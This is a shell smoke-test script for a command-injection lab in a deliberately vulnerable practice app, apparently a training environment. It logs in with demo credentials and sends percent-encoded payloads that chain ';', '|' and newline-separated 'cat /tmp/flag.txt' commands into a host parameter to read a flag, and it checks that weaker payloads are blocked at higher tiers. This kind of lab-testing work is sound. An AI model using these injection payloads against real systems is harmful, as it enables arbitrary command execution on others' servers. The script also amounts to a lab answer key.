# Smoke test for lab 16 — Basic OS Command Injection. Sourced by labs/smoke-test.sh.
#
# Netcheck runs `nslookup <host>` on the shell (child_process.exec → /bin/sh -c), so shell
# metacharacters in <host> run arbitrary commands. The flag is in /tmp/flag.txt; read it via the
# command output. Payloads are percent-encoded so the metacharacters survive the query parser
# (notably `;` = %3B, which the parser would otherwise treat as a delimiter) and arrive literal.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker technique at a stronger tier must be BLOCKED (no flag).
#   medium: the low payload (`;`) is stripped → nslookup gets junk args → no command run → no flag.
#   high:   the medium payload (`|`) is stripped → same → no flag.
SMOKE_NEG="medium high"

JAR="/tmp/zaplab16_jar_$$"
_flag() { grep -oE 'FLAG\{[^}]+\}' | head -1; }

_login_demo() { # base_url
  curl -s -c "$JAR" -o /dev/null -X POST "$1/api/login" \
    -H 'content-type: application/json' --data '{"username":"demo","password":"demo123"}'
}

# host value goes into the query verbatim (already percent-encoded per payload).
_check() { curl -s -b "$JAR" "$1/api/check?host=$2"; }

smoke_solve() { # base_url level
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    low)    _check "$B" '127.0.0.1%3Bcat%20/tmp/flag.txt' | _flag ;;   # ;  command chain
    medium) _check "$B" '127.0.0.1%7Ccat%20/tmp/flag.txt' | _flag ;;   # |  pipe (cat file ignores stdin)
    high|impossible)
            _check "$B" '127.0.0.1%0Acat%20/tmp/flag.txt' | _flag ;;   # newline separator
  esac
}

smoke_block() { # base_url level — a weaker technique that MUST be blocked at this tier
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    medium) _check "$B" '127.0.0.1%3Bcat%20/tmp/flag.txt' | _flag ;;   # low technique (;) → stripped → no flag
    high)   _check "$B" '127.0.0.1%7Ccat%20/tmp/flag.txt' | _flag ;;   # medium technique (|) → stripped → no flag
  esac
}
